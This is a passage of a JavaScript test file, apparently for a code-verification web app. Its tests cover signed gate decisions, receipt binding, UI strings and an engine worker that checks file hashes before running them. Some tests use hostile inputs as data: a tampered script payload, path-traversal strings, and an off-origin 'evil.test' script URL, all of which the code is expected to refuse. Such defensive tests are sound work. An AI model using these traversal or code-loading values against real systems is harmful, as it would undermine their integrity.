  const source = readFileSync(workerPath, "utf8");
  assert.ok(source.includes("parseJsonKeepingWideIntegers(web.run("));
  assert.equal(/JSON\.parse\(web\.run\(/.test(source), false);
  const manifest = JSON.parse(read("public/domainre/engine/manifest.json"));
  const bytes = readFileSync(workerPath);
  assert.equal(manifest.files["engine-worker.mjs"].bytes, bytes.length);
  assert.equal(manifest.files["engine-worker.mjs"].sha256, createHash("sha256").update(bytes).digest("hex"));
});

// ---------------------------------------------------------------------------------------------
// V3-10: security case CI gate (the CLI runs are in tests/security-case.test.mjs)
// ---------------------------------------------------------------------------------------------
test("V3-10 policyGateOutcome passes only the exact signed decision PASS", () => {
  const { policyGateOutcome } = loadPure(join(SITE, "tools/security_case.mjs"), ["policyGateOutcome"]);
  assert.deepEqual(policyGateOutcome({ policy: { decision: "PASS" } }), { passed: true, decision: "PASS" });
  assert.deepEqual(policyGateOutcome({ policy: { decision: "FAIL" } }), { passed: false, decision: "FAIL" });
  assert.deepEqual(policyGateOutcome({ policy: { decision: "UNVERIFIABLE" } }), { passed: false, decision: "UNVERIFIABLE" });
  assert.deepEqual(policyGateOutcome({ policy: { decision: "pass" } }), { passed: false, decision: "pass" });
  assert.deepEqual(policyGateOutcome({ policy: {} }), { passed: false, decision: null });
  assert.deepEqual(policyGateOutcome({}), { passed: false, decision: null });
  const readme = read("tools/security-package/README.md");
  assert.ok(readme.includes("node tools/security_case.mjs gate"));
  assert.ok(readme.includes("--require-policy-pass"));
});

// ---------------------------------------------------------------------------------------------
// House rule: the helper code and copy added for these fixes carry no em or en dashes.
// ---------------------------------------------------------------------------------------------
test("no em or en dashes in the review-pure helpers or the new UI strings", () => {
  for (const path of [verifierPath, join(SCRIPTS, "suite.js"), join(SCRIPTS, "pilot.js"), viewerPath, join(SCRIPTS, "domain.js"), ...(hasDomainEngine ? [workerPath] : []), join(SITE, "tools/security_case.mjs")]) {
    for (const match of readFileSync(path, "utf8").matchAll(/\/\/ <review-pure name="(\w+)">\n([\s\S]*?)\/\/ <\/review-pure>/g)) {
      assert.equal(DASHES.test(match[2]), false, `${path}: ${match[1]}`);
    }
  }
  for (const page of ["public/index.html", "public/ko/index.html"]) {
    const strings = jsonBlock(read(page), "vc-strings");
    for (const key of ["claimSpanInvalid", "claimNotChecked", "claimNoteLabel", "editorialScope", "sealScope"]) {
      assert.equal(DASHES.test(strings[key]), false, `${page} ${key}`);
    }
  }
});

// ---------------------------------------------------------------------------------------------
// Round 2 (Review pass 3) frontend findings: V3-2, V3-6, N7, P3-N1 .. P3-N8
// ---------------------------------------------------------------------------------------------
// Read lazily so that, run against older scripts (VERICULL_SCRIPTS_DIR), each test fails on its own.
const UI_FALLBACK = (() => {
  try {
    return loadPure(verifierPath, ["UI_FALLBACK"]).UI_FALLBACK;
  } catch {
    return {};
  }
})();
const dropStrings = (keys) => (html) =>
  html.replace(/(<script type="application\/json" id="vc-strings">)([\s\S]*?)(<\/script>)/, (_, open, body, close) => {
    const strings = JSON.parse(body);
    for (const key of keys) delete strings[key];
    return `${open}${JSON.stringify(strings)}${close}`;
  });

test("R2 V3-2 a page without the disclosure strings still shows them in English, never undefined", async () => {
  const { $ } = await bootVerifier("en", (doc) => {
    doc.dossiers[0].claims[0].note_en = "Editorial note";
    return doc;
  }, dropStrings(["editorialScope", "claimNoteLabel", "sealScope"]));
  for (const key of ["editorialScope", "claimNoteLabel", "sealScope"]) assert.ok(UI_FALLBACK[key] && !DASHES.test(UI_FALLBACK[key]), key);
  assert.equal($("wb-editorial-scope").textContent, UI_FALLBACK.editorialScope);
  assert.equal($("wb-case-summary").dataset.sealScope, "unsigned");
  assert.ok($("wb-seal-callout").textContent.includes(UI_FALLBACK.sealScope));
  const note = $("wb-claims").querySelectorAll("p.claim-note").find((p) => p.textContent);
  assert.equal(note.textContent, `${UI_FALLBACK.claimNoteLabel}: Editorial note`);
  for (const el of [$("wb-seal-callout"), $("wb-claims"), $("wb-editorial-scope")]) assert.equal(el.textContent.includes("undefined"), false);
});

test("R2 V3-2 uiTextFrom: empty or missing strings fall back; render_pages requires the keys in EN and KO", () => {
  const block = pureBlock(verifierPath, "UI_FALLBACK");
  // eslint-disable-next-line no-new-func
  const { uiTextFrom } = new Function(`"use strict";\n${block}\nreturn { uiTextFrom };`)();
  assert.equal(uiTextFrom({ sealScope: "" }, "sealScope"), UI_FALLBACK.sealScope);
  assert.equal(uiTextFrom({ sealScope: "   " }, "sealScope"), UI_FALLBACK.sealScope);
  assert.equal(uiTextFrom({ sealScope: 7 }, "sealScope"), UI_FALLBACK.sealScope);
  assert.equal(uiTextFrom(null, "claimNoteLabel"), UI_FALLBACK.claimNoteLabel);
  assert.equal(uiTextFrom({ claimNoteLabel: "미서명 설명" }, "claimNoteLabel"), "미서명 설명");
  assert.equal(uiTextFrom({}, "noSuchKey"), "noSuchKey");
  const renderer = read("tools/render_pages.py");
  assert.ok(renderer.includes('vc-strings.{required} must be a nonempty string'));
  for (const key of ["sealMemberUnverifiedTitle", "casePending", "rtlPending", "sarifRequestMismatch", "duplicateCaseIds", "rtlClaimHead", "rtlAbsentVerified", "rtlLatchKpi"]) {
    assert.equal(renderer.split(`"${key}"`).length - 1 >= 2, true, `render_pages.py defines ${key} in both languages`);
  }
  assert.ok(/"engineTimeout": L\("[^"]+", "[^"]+"\)/.test(renderer), "vd-strings.engineTimeout in EN and KO");
  for (const page of ["public/index.html", "public/ko/index.html"]) {
    const strings = jsonBlock(read(page), "vc-strings");
    for (const key of ["editorialScope", "claimNoteLabel", "sealScope"]) assert.ok(typeof strings[key] === "string" && strings[key].trim(), `${page} ${key}`);
  }
});

test("R2 P3-N1 an authentic record outside the pinned bundle is not called the original case", async () => {
  const intact = await bootVerifier("en");
  await settle(() => intact.$("wb-seal-callout").dataset.caseState === "original", "pinned bundle: original case");
  assert.ok(intact.$("wb-seal-callout").textContent.includes(intact.strings.sealIntactTitle));

  // Two authentic records swapped: each signature is valid, the pinned bundle hash is not.
  const { $, strings } = await bootVerifier("en", (doc) => {
    [doc.dossiers[0], doc.dossiers[1]] = [doc.dossiers[1], doc.dossiers[0]];
    return doc;
  });
  await settle(() => $("wb-seal-callout").dataset.caseState && $("wb-seal-callout").dataset.caseState !== "pending", "seal settled");
  const seal = $("wb-seal-callout");
  assert.equal(seal.dataset.caseState, "member-unverified");
  assert.equal(seal.textContent.includes(strings.sealIntactTitle), false, "not labelled RECEIPT VERIFIED");
  assert.ok(seal.textContent.includes(strings.sealMemberUnverifiedTitle || UI_FALLBACK.sealMemberUnverifiedTitle));
  assert.ok(seal.classList.contains("is-broken"));
  assert.ok($("wb-bundle-status").classList.contains("is-tampered"));

  const { pinnedMembership } = loadPure(verifierPath, ["pinnedMembership"]);
  assert.equal(pinnedMembership({ allIntact: true }, null, 0, "x"), true);
  assert.equal(pinnedMembership({ allIntact: false }, { allIntact: true, results: [{ intact: true, computedRecordSha256: "a" }] }, 0, "a"), true);
  assert.equal(pinnedMembership({ allIntact: false }, { allIntact: true, results: [{ intact: true, computedRecordSha256: "a" }] }, 0, "b"), false);
  assert.equal(pinnedMembership({ allIntact: false }, { allIntact: false, results: [{ intact: true, computedRecordSha256: "a" }] }, 0, "a"), false);
  assert.equal(pinnedMembership(null, null, 0, "a"), false);
});

test("R2 P3-N2 repeated case IDs: editing is refused, and the editor binds to the record object", async () => {
  const { duplicateCaseIds, boundRecord } = loadPure(verifierPath, ["duplicateCaseIds", "boundRecord"]);
  assert.deepEqual(duplicateCaseIds([{ case_id: "A" }, { case_id: "B" }, { case_id: "A" }]), ["A"]);
  assert.deepEqual(duplicateCaseIds([{ case_id: "A" }, { case_id: "B" }]), []);
  const first = { case_id: "A" };
  const second = { case_id: "A" };
  const sourceEl = { dataset: { boundCaseId: "A", bindGen: "2" } };
  assert.equal(boundRecord([first, second], sourceEl, { rec: second, gen: 2 }), second, "the bound object, not the first equal ID");
  assert.equal(boundRecord([first, second], sourceEl, { rec: second, gen: 1 }), null, "an older generation binds nothing");
  assert.equal(boundRecord([first], sourceEl, { rec: second, gen: 2 }), null, "a record no longer in the document");
  assert.equal(boundRecord([first, second], sourceEl, null), null);

  const { $, data } = await bootVerifier("en", (doc) => {
    doc.dossiers[1].case_id = doc.dossiers[0].case_id;
    return doc;
  });
  await settle(() => $("wb-action-status").textContent, "duplicate refusal reported");
  assert.match($("wb-action-status").textContent, new RegExp(data.dossiers[0].case_id.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")));
  assert.equal($("wb-source").disabled, true, "editor disabled");
  assert.ok($("wb-claims").querySelectorAll("input").every((input) => input.disabled), "claim fields disabled");
  const before = $("wb-source").value;
  $("wb-source").value = `${before}\n// typed`;
  $("wb-source").dispatch("input");
  await new Promise((resolve) => setTimeout(resolve, 30));
  assert.equal($("wb-seal-callout").dataset.caseState === "pending", false, "the refused edit started no render");
});

test("R2 P3-N3 switching cases and accepting edits mark the verdict and seal pending synchronously", async () => {
  const { $, data } = await bootVerifier("en");
  await settle(() => $("wb-seal-callout").dataset.caseState === "original", "case A settled");
  const pending = UI_FALLBACK.casePending;
  $("wb-queue-list").children[1].click();
  const seal = $("wb-seal-callout");
  assert.equal(seal.dataset.caseState, "pending", "seal pending before any await");
  assert.equal(seal.getAttribute("aria-busy"), "true");
  assert.equal(seal.textContent.includes("RECEIPT VERIFIED"), false, "case A's intact seal is gone");
  assert.equal($("wb-verdict-code").textContent, jsonBlock(read("public/index.html"), "vc-strings").casePending || pending);
  await settle(() => seal.dataset.caseState === "original" && $("wb-file-path").textContent === data.dossiers[1].file_path, "case B settled");

  const source = $("wb-source");
  source.value = `${source.value}\n// accepted edit`;
  source.dispatch("input");
  assert.equal(seal.dataset.caseState, "pending", "an accepted edit marks the seal pending at once");
  await settle(() => seal.dataset.caseState !== "pending", "edit settled");
  assert.notEqual(seal.dataset.caseState, "original");

  $("wb-rtl-tab").click();
  const receipt = $("wb-rtl-receipt");
  assert.equal(receipt.dataset.rtlState, "pending", "RTL receipt pending before its first await");
  assert.equal($("wb-rtl-claims").children.length, 0);
  await settle(() => receipt.dataset.rtlState && receipt.dataset.rtlState !== "pending", "RTL settled");
});

test("R2 N7 sarifRequestProjection mirrors the Worker's request binding", () => {
  // eslint-disable-next-line no-new-func
  const { sarifRequestProjection, sarifSummaryBound } = new Function(`"use strict";\n${pureBlock(verifierPath, "sarifRequestProjection")}\nreturn { sarifRequestProjection, sarifSummaryBound };`)();
  const cands = [{ case_id: "x" }];
  // R3 N7: the projection also carries the normalized scan identity (null when none was sent).
  assert.deepEqual(sarifRequestProjection({ candidates: cands }), { mode: "candidates", inputs: cands, scanRef: null });
  const sarif = { runs: [{ results: [] }] };
  assert.deepEqual(sarifRequestProjection({ sarif }), { mode: "sarif", inputs: { files: {}, sarif }, scanRef: null });
  assert.deepEqual(sarifRequestProjection({ sarif, files: { a: "b" } }), { mode: "sarif", inputs: { files: { a: "b" }, sarif }, scanRef: null });
  const top = { runs: [{ results: [] }], version: "2.1.0" };
  assert.deepEqual(sarifRequestProjection(top), { mode: "sarif", inputs: { files: {}, sarif: top }, scanRef: null });
  for (const bad of [null, [], "x", { candidates: cands, sarif }, { sarif, runs: [] }, { candidates: cands, files: {} }, { candidates: {} }, { sarif: { runs: {} } }, { sarif, files: [] }, {}]) {
    assert.equal(sarifRequestProjection(bad), null, JSON.stringify(bad));
  }
  const digest = "a".repeat(64);
  const proj = { mode: "sarif" };
  assert.equal(sarifSummaryBound({ input_mode: "sarif", request_candidates_sha256: digest }, proj, digest), true);
  assert.equal(sarifSummaryBound({ input_mode: "candidates", request_candidates_sha256: digest }, proj, digest), false);
  assert.equal(sarifSummaryBound({ input_mode: "sarif", request_candidates_sha256: "b".repeat(64) }, proj, digest), false);
  assert.equal(sarifSummaryBound({ input_mode: "sarif", request_candidates_sha256: digest }, proj, null), false);
  assert.equal(sarifSummaryBound(undefined, proj, digest), false);
});

test("R2 N7 browser SARIF gate shows no decision for a receipt bound to another request", async () => {
  const data = bundle();
  let served = 0;
  const { $ } = await bootVerifier("en", (doc) => doc, undefined, async (url) => {
    if (url !== "/api/v1/sarif-gate") throw new TypeError("network disabled in tests");
    served += 1;
    // A PASSED receipt for some other scan: right shape, other request digest.
    return jsonResponse({
      status: "sarif_gated",
      gate_passed: true,
      dossiers: [data.dossiers[0]],
      summary: { total_sarif_results: 1, culled_unanchored: 0, quarantined_holds: 0, blocking: 0, confirmed_blocking_findings: 0, review_required: 0, gate_status: "PASSED", input_mode: "sarif", request_candidates_sha256: "0".repeat(64) },
      signing: { gate_signature_hex: "00".repeat(64) },
    });
  });
  $("wb-sarif-run-btn").click();
  await settle(() => served === 1 && $("wb-sarif-status").dataset.sarifState && $("wb-sarif-status").dataset.sarifState !== "running", "gate answered");
  assert.equal($("wb-sarif-status").dataset.sarifState, "unbound");
  assert.equal($("wb-sarif-status").textContent, jsonBlock(read("public/index.html"), "vc-strings").sarifRequestMismatch || UI_FALLBACK.sarifRequestMismatch);
  assert.equal($("wb-sarif-status").textContent.includes("PASSED"), false, "no PASSED decision is painted");
  assert.equal($("wb-sarif-results").children.length, 0);
  const source = readFileSync(verifierPath, "utf8");
  assert.ok(
    source.includes("{ requireGateSig: true, expectedRequestSha256, expectedScanRef: projection.scanRef }"),
    "the core verifier gets the expected digest and the normalized scan identity"
  );
});

test("R2 N7 the expected digest is the core's sarifRequestSha256 of the projected request", async () => {
  const core = await import(pathToFileURL(join(SCRIPTS, "verifier-core.js")).href);
  if (typeof core.sarifRequestSha256 !== "function") {
    // Without the core helper the page has no expected digest and so never paints a decision
    // (the previous test). That is the fail-closed state; there is nothing more to compare here.
    assert.equal(typeof core.sarifRequestSha256, "undefined");
    return;
  }
  const { sarifRequestProjection } = loadPure(verifierPath, ["sarifRequestProjection"]);
  const body = { files: { "a.c": "int x;\n" }, sarif: { runs: [{ results: [] }] } };
  const proj = sarifRequestProjection(body);
  const canonical = (v) => (Array.isArray(v) ? `[${v.map(canonical).join(",")}]` : v && typeof v === "object" ? `{${Object.keys(v).sort().map((k) => `${JSON.stringify(k)}:${canonical(v[k])}`).join(",")}}` : JSON.stringify(v));
  const expected = createHash("sha256").update(`VERICULL-SARIF-REQUEST-V4\n${canonical(proj.inputs)}`).digest("hex");
  assert.equal(await core.sarifRequestSha256(proj.inputs), expected);
});

test("R2 V3-6 a receipt download overtaken by a new token is not fetched or saved", async () => {
  const pending = [];
  const tokens = ["vc_oss_tokA.0a", "vc_oss_tokB.0b", "tok-C"];
  let blobs = 0;
  const tokenData = (token, n) => ({ token, token_id: `id-${token}`, quota_remaining: n, quota_total: 100, calls_used: 100 - n, expires_at: "2027-01-01T00:00:00Z", verify_public_key_hex: "418f3ba915d9efa93729d6db323f307b65ffdf476c7228247320542a2b17e03e" });
  const { doc } = installPage("public/pilot/index.html", "en", async (url, init = {}) => {
    const auth = init.headers && init.headers.authorization;
    if (url === "/api/v1/tokens/issue") return jsonResponse(tokenData(tokens.shift(), 100));
    if (url === "/api/v1/adjudicate") return jsonResponse({ dossier: { verdict_code: "V", provenance_seal_hash: auth }, receipt_url: `/api/v1/receipts/${pilotReceiptId(auth)}`, receipt_id: pilotReceiptId(auth), persisted: true });
    if (url === "/api/v1/tokens/inspect") return jsonResponse(tokenData(auth.slice(7), 42));
    const gate = deferred();
    pending.push({ url: String(url), auth, gate });
    await gate.promise;
    return jsonResponse({ ok: true });
  });
  globalThis.URL.createObjectURL = () => { blobs += 1; return "blob:review"; };
  globalThis.URL.revokeObjectURL = () => {};
  await importPageScript("pilot.js", ["verifier-core.js"]);
  const $ = (id) => doc.getElementById(id);
  $("token-form").dispatch("submit");
  await settle(() => $("token-value").textContent === "vc_oss_tokA.0a", "token A");
  $("token-test-btn").dispatch("click");
  await settle(() => $("token-test-box").hidden === false, "probe A shown");

  // In flight: token B is issued while the receipt is being read; nothing is saved afterwards.
  $("token-receipt-link").dispatch("click");
  await settle(() => pending.length === 1, "receipt A requested");
  $("token-form").dispatch("submit");
  await settle(() => $("token-value").textContent === "vc_oss_tokB.0b", "token B issued during the download");
  pending[0].gate.resolve();
  await new Promise((resolve) => setTimeout(resolve, 30));
  assert.equal(blobs, 0, "no Blob and no download for the stale receipt");

  // Before the fetch: the old link no longer starts a request at all.
  $("token-receipt-link").dispatch("click");
  await new Promise((resolve) => setTimeout(resolve, 30));
  assert.equal(pending.length, 1, "a stale link sends no request");
  assert.equal(blobs, 0);
});

test("R2 P3-N4 rtlClaimRows: invalid span, failed positive, verified absence and failed absence are distinct", () => {
  const { rtlClaimRows, RTL_UI_FALLBACK } = loadPure(join(SCRIPTS, "suite.js"), ["RTL_UI_FALLBACK", "rtlClaimRows"]);
  const fill = (t, v) => t.replace(/\{(\w+)\}/g, (_, k) => String(v[k]));
  const res = { matched_offsets: [-1, -1, -1, 12, 40], comment_shadow_offsets: [-1, 5, -1, -1, -1], sweep_digest_hex: "0xd" };
  const sweep = {
    claimResults: [{ must_be_absent: 1 }, { must_be_absent: 0 }, { must_be_absent: 1 }, { must_be_absent: 1 }, { must_be_absent: 0 }],
    claim_satisfied: [false, false, true, false, true],
    claim_span_invalid: [true, false, false, false, false],
  };
  const rows = rtlClaimRows(res, sweep, {}, fill);
  assert.deepEqual(rows.map((r) => r.state), ["span-invalid", "positive-fail", "absent-verified", "absent-fail", "positive-pass"]);
  assert.equal(rows[0].cells[1], RTL_UI_FALLBACK.rtlSpanInvalid);
  assert.equal(rows[0].cells[2], RTL_UI_FALLBACK.rtlNotApplicable, "an invalid span shows no absent offset");
  assert.equal(rows[2].cells[1], RTL_UI_FALLBACK.rtlAbsentVerified);
  assert.equal(rows[3].cells[2], "@12");
  for (const row of rows) assert.equal(row.cells.some((c) => /WARN|CLEAN|absent \(-1\)/.test(String(c))), false, "no latch status or bare -1 in a claim row");
  assert.deepEqual(rtlClaimRows(res, null, {}, fill).map((r) => r.state), ["unknown", "unknown", "unknown", "unknown", "unknown"]);
  assert.equal(rtlClaimRows(res, { ...sweep, lexer_ambiguous: true }, {}, fill)[2].state, "ambiguous");
  assert.equal(RTL_UI_FALLBACK.rtlClaimHead.includes("LATCH RISK"), false);
  assert.match(RTL_UI_FALLBACK.rtlLatchKpi, /MODULE TELEMETRY/);
});

test("R2 P3-N4 Suite RTL table: an out-of-range absence claim reads as invalid span, latch risk is module telemetry", async () => {
  const data = bundle();
  const { doc } = installPage("public/suite/index.html", "en", async (url) => {
    if (String(url).startsWith("/data/forensic-dossiers.json")) return jsonResponse(data);
    throw new TypeError("network disabled in tests");
  });
  globalThis.window.location.hash = "#rtl-prove";
  await importPageScript("suite.js", ["verifier-core.js"]);
  const input = doc.getElementById("suite-json-input");
  const body = doc.getElementById("suite-detail-body");
  await settle(() => body.children.length > 0 && input.value.includes("invariant_claims"), "RTL preset rendered");
  const payload = JSON.parse(input.value);
  const idx = payload.invariant_claims.findIndex((claim) => claim.must_be_absent === 1);
  assert.ok(idx >= 0);
  payload.invariant_claims[idx] = { ...payload.invariant_claims[idx], span_start: payload.rtl_source.length + 100, span_end: 0 };
  input.value = JSON.stringify(payload, null, 2);
  input.dispatch("input");
  await settle(() => body.children[idx] && body.children[idx].dataset.claimState === "span-invalid", "invalid span row");
  const row = body.children[idx];
  assert.match(row.textContent, /invalid span/);
  assert.equal(/absent \(-1\)|CLEAN|WARN/.test(row.textContent), false);
  assert.match(doc.getElementById("suite-verdict-line").textContent, /INVARIANT_VIOLATION/);
  const kpis = doc.getElementById("suite-kpi-grid").textContent;
  assert.match(kpis, /MODULE TELEMETRY · LATCH RISK|모듈 텔레메트리/);
  assert.equal(doc.getElementById("suite-detail-head").textContent.includes("LATCH"), false);
  for (const tr of body.children) assert.ok(["span-invalid", "positive-pass", "positive-fail", "absent-verified", "absent-fail", "ambiguous", "unknown"].includes(tr.dataset.claimState));
});

test("R2 P3-N5 confinedEnginePath keeps runtime paths inside the same-origin engine folder", domainSkipOpt, () => {
  const { confinedEnginePath } = loadPure(workerPath, ["confinedEnginePath"]);
  const base = new URL("https://vericull.test/domainre/engine/engine-worker.mjs");
  assert.equal(confinedEnginePath("capstone/capstone.js", base).href, "https://vericull.test/domainre/engine/capstone/capstone.js");
  assert.equal(confinedEnginePath("pyodide/314.0.7/", base).href, "https://vericull.test/domainre/engine/pyodide/314.0.7/");
  for (const bad of ["", "../x.js", "a/../../x.js", "./a.js", "/abs.js", "https://evil.test/x.js", "//evil.test/x.js", "a\\b.js", "a.js?x=1", "a.js#f", "%2e%2e/x.js", "data:text/javascript,1", "a//b.js", 7, null]) {
    assert.throws(() => confinedEnginePath(bad, base), /engine path refused/, String(bad));
  }
});

async function bootEngineWorker({ tamper = {}, manifestEdit = (m) => m } = {}) {
  const engineDir = join(SITE, "public/domainre/engine");
  const base = "https://vericull.test/domainre/engine/";
  const fetched = [];
  const messages = [];
  const fakeFetch = async (input) => {
    const href = String(input instanceof URL ? input.href : input);
    fetched.push(href);
    assert.ok(href.startsWith(base), `worker fetched outside its folder: ${href}`);
    const name = href.slice(base.length);
    let bytes = name === "manifest.json"
      ? Buffer.from(JSON.stringify(manifestEdit(JSON.parse(readFileSync(join(engineDir, "manifest.json"), "utf8")))))
      : readFileSync(join(engineDir, name));
    if (tamper[name]) bytes = Buffer.concat([bytes, Buffer.from(tamper[name])]);
    return new Response(bytes, { status: 200 });
  };
  globalThis.self = { location: { href: `${base}engine-worker.mjs` }, postMessage: (m) => messages.push(m), fetch: fakeFetch };
  const dir = mkdtempSync(join(tmpdir(), "vericull-engine-"));
  loaded.push(dir);
  copyFileSync(workerPath, join(dir, "engine-worker.mjs"));
  await import(pathToFileURL(join(dir, "engine-worker.mjs")).href);
  await settle(() => messages.length > 0, "worker reported");
  return { messages, fetched, self: globalThis.self };
}

test("R2 P3-N5 engine worker refuses a swapped capstone.js before executing it", domainSkipOpt, async () => {
  const { messages, fetched, self: scope } = await bootEngineWorker({ tamper: { "capstone/capstone.js": "\nself.PWNED = true;\n" } });
  assert.equal(messages[0].type, "engine-error");
  assert.match(messages[0].message, /capstone\/capstone\.js is not the file the manifest lists/);
  assert.equal(scope.PWNED, undefined);
  assert.equal(scope.MCapstone, undefined, "Capstone never ran");
  assert.equal(fetched.some((href) => href.includes("pyodide")), false, "nothing further was loaded");
});

test("R2 P3-N5 engine worker refuses an unlisted pyodide.mjs digest and a path outside its folder", domainSkipOpt, async () => {
  const unlisted = await bootEngineWorker({ manifestEdit: (m) => { delete m.files[`${m.pyodide.path}pyodide.mjs`]; return m; } });
  assert.equal(unlisted.messages[0].type, "engine-error");
  assert.match(unlisted.messages[0].message, /pyodide\.mjs has no SHA-256 in the manifest/);
  assert.equal(unlisted.fetched.filter((href) => !href.endsWith("manifest.json")).length, 0, "nothing executable was fetched");

  const escaped = await bootEngineWorker({ manifestEdit: (m) => { m.pyodide.path = "../../evil/"; return m; } });
  assert.equal(escaped.messages[0].type, "engine-error");
  assert.match(escaped.messages[0].message, /refused/);

  // The runtime modules go through the same checked import as Capstone (Node cannot import the
  // blob: URL itself, so this part is read from the source), and every file Pyodide fetches for
  // itself goes through the verifying fetch.
  const source = readFileSync(workerPath, "utf8");
  assert.ok(source.includes("importChecked(`${runtimeDir}pyodide.mjs`)"));
  assert.ok(source.includes("importChecked(`${runtimeDir}pyodide.asm.mjs`)"));
  assert.ok(source.includes("self.fetch = verifyingFetch;"));
  assert.equal(/import\(new URL\(/.test(source), false, "no import of an unchecked URL");
  assert.ok(source.includes("createPyodideModule: asm.default"));
  const manifest = JSON.parse(read("public/domainre/engine/manifest.json"));
  for (const name of ["capstone/capstone.js", "capstone-decode.js", `${manifest.pyodide.path}pyodide.mjs`, `${manifest.pyodide.path}pyodide.asm.mjs`]) {
    assert.match(manifest.files[name].sha256, /^[0-9a-f]{64}$/, `${name} is pinned in the manifest`);
  }
});

test("R2 P3-N6 createStartup: drop and the timeout settle the startup promise exactly once", async () => {
  const timers = [];
  const fakeSetTimeout = (fn, ms) => { timers.push({ fn, ms, cleared: false }); return timers.length - 1; };
  const fakeClearTimeout = (id) => { if (timers[id]) timers[id].cleared = true; };
  const { createStartup } = loadPure(join(SCRIPTS, "domain.js"), ["createStartup"], { setTimeout: fakeSetTimeout, clearTimeout: fakeClearTimeout });

  const dropped = createStartup(1000, () => new Error("timeout"));
  dropped.settle(new Error("stopped by the visitor"));
  await assert.rejects(dropped.promise, /stopped by the visitor/);
  assert.equal(timers[0].cleared, true, "the timer is cleared when drop() settles");
  dropped.resolve();
  assert.equal(dropped.isOpen(), false);

  const slow = createStartup(1000, () => new Error("did not start in time"));
  assert.equal(timers[1].ms, 1000);
  timers[1].fn();
  await assert.rejects(slow.promise, /did not start in time/);

  const ok = createStartup(1000, () => new Error("x"));
  ok.resolve();
  await ok.promise;
  ok.settle(new Error("late drop"));
  assert.equal(timers[2].cleared, true);
});

test("R2 P3-N6 Domain page: Stop during engine start releases the analysis; a stuck start times out", domainSkipOpt, async () => {
  const workers = [];
  class FakeWorker {
    constructor() { this.listeners = {}; this.terminated = false; this.posted = []; workers.push(this); }
    addEventListener(type, fn) { (this.listeners[type] ||= []).push(fn); }
    postMessage(m) { this.posted.push(m); }
    terminate() { this.terminated = true; }
  }
  const startupTimers = [];
  const realSetTimeout = globalThis.setTimeout;
  const realClearTimeout = globalThis.clearTimeout;
  globalThis.Worker = FakeWorker;
  globalThis.setTimeout = (fn, ms, ...rest) => {
    if (ms === 180000) { startupTimers.push({ fn, cleared: false }); return { startup: startupTimers.length - 1 }; }
    return realSetTimeout(fn, ms, ...rest);
  };
  globalThis.clearTimeout = (id) => {
    if (id && typeof id === "object" && "startup" in id) startupTimers[id.startup].cleared = true;
    else realClearTimeout(id);
  };
  try {
    const manifest = JSON.parse(read("public/domainre/engine/manifest.json"));
    const { doc, html } = installPage("public/domainre/index.html", "en", async (url) => {
      if (String(url).endsWith("/domainre/engine/manifest.json")) return jsonResponse(manifest);
      throw new TypeError("network disabled in tests");
    });
    const S = jsonBlock(html, "vd-strings");
    await importPageScript("domain.js");
    const $ = (id) => doc.getElementById(id);
    await settle(() => $("vd-file").disabled === false, "manifest shown");
    const file = { name: "a.out", size: 16, arrayBuffer: async () => new ArrayBuffer(16) };
    $("vd-file").files = [file];
    $("vd-file").dispatch("change");
    await settle(() => workers.length === 1, "engine worker started");
    $("vd-stop").dispatch("click");
    assert.equal(workers[0].terminated, true);
    assert.equal(startupTimers[0].cleared, true, "the pending start was settled by Stop");
    await new Promise((resolve) => realSetTimeout(resolve, 20));
    assert.equal($("vd-status").textContent, S.stopped);
    assert.equal(workers[0].posted.length, 0, "the stopped file was never handed to a worker");

    $("vd-file").files = [file];
    $("vd-file").dispatch("change");
    await settle(() => workers.length === 2, "second start");
    startupTimers[1].fn();
    await settle(() => $("vd-status").textContent.startsWith(S.engineError), "timeout reported");
    assert.ok($("vd-status").textContent.includes(S.engineTimeout || "did not say it was ready in time"));
    assert.equal(workers[1].terminated, true);
    assert.equal($("vd-stop").hidden, true);
  } finally {
    globalThis.setTimeout = realSetTimeout;
    globalThis.clearTimeout = realClearTimeout;
    delete globalThis.Worker;
  }
});

test("R2 P3-N7 previewWindow: a hard line, character and page budget; search keeps only shown rows", () => {
  const limits = { MAX_PREVIEW_LINES: 400, MAX_PREVIEW_PAGES: 5, MAX_RENDER_CHARS: 1000000 };
  const { previewWindow } = loadPure(viewerPath, ["previewWindow"], limits);
  const lines = Array.from({ length: 200000 }, (_, i) => `x${i}`);
  const first = previewWindow(lines, null, 1);
  assert.equal(first.items.length, 400);
  assert.equal(first.total, 200000);
  assert.equal(first.canShowMore, true);
  const many = previewWindow(lines, null, 1e9);
  assert.equal(many.items.length, 2000, "never more than MAX_PREVIEW_PAGES pages");
  assert.equal(many.canShowMore, false);
  assert.equal(many.hidden, 198000);

  const search = previewWindow(lines, /x1/g, 1);
  assert.equal(search.items.length, 400, "only the rows shown are retained");
  assert.equal(search.total, lines.filter((l) => l.includes("x1")).length, "every matching line is counted");
  assert.ok(search.hitCount >= search.total);

  const wide = previewWindow(["a".repeat(3000000), "b"], null, 1);
  assert.equal(wide.items.length, 1);
  assert.equal(wide.items[0].text.length, 1000000);
  assert.equal(wide.items[0].cut, true);
  assert.equal(wide.budgetHit, true);
  assert.equal(wide.canShowMore, false);
  const chars = many.items.reduce((n, item) => n + item.text.length, 0);
  assert.ok(chars <= 1000000);

  const source = readFileSync(viewerPath, "utf8");
  assert.equal(source.includes("current.expanded"), false, "no unbounded expand-all");
  assert.ok(source.includes("var marks = { left: MAX_TOTAL_MARKS };"), "one mark budget per render");
});

test("R2 P3-N8 the exact-bytes label needs a bound Blob; otherwise Download is labelled a fresh fetch", () => {
  const { downloadScopeText } = loadPure(viewerPath, ["downloadScopeText"]);
  assert.equal(downloadScopeText(true, false), " (exact bytes via Download)");
  assert.match(downloadScopeText(false, false), /fresh fetch/);
  assert.equal(downloadScopeText(false, false).includes("exact bytes"), false);
  assert.match(downloadScopeText(false, true), /새로 받아옴/);
  const source = readFileSync(viewerPath, "utf8");
  assert.ok(source.includes("var blobBound = bindDownloadBlob(entry.blob);"));
  assert.ok(source.includes("downloadScopeText(blobBound, ko)"));
  assert.equal(/\(exact bytes via Download\)"\)\s*\n\s*: sizeTxt/.test(source), false);
});

test("R2 N7 a receipt bound to this request still needs its gate signature before a decision is shown", async () => {
  const core = await import(pathToFileURL(join(SCRIPTS, "verifier-core.js")).href);
  assert.equal(typeof core.sarifRequestSha256, "function", "verifier-core.js exports sarifRequestSha256 (contract C4)");
  // eslint-disable-next-line no-new-func
  const { sarifRequestProjection } = new Function(`"use strict";\n${pureBlock(verifierPath, "sarifRequestProjection")}\nreturn { sarifRequestProjection };`)();
  const data = bundle();
  let bound = null;
